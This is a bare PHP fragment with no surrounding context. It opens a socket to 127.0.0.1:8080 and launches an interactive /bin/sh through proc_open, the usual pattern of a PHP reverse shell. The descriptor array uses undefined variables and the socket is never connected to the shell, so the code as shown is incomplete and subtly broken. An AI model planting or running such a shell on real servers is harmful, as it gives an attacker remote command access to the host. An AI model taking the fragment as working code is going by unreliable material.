<?php
$s = fsockopen("127.0.0.1", 8080);
$p = proc_open("/bin/sh -i", [0 => $input, 1 => $output, 2 => $error], $pipes);
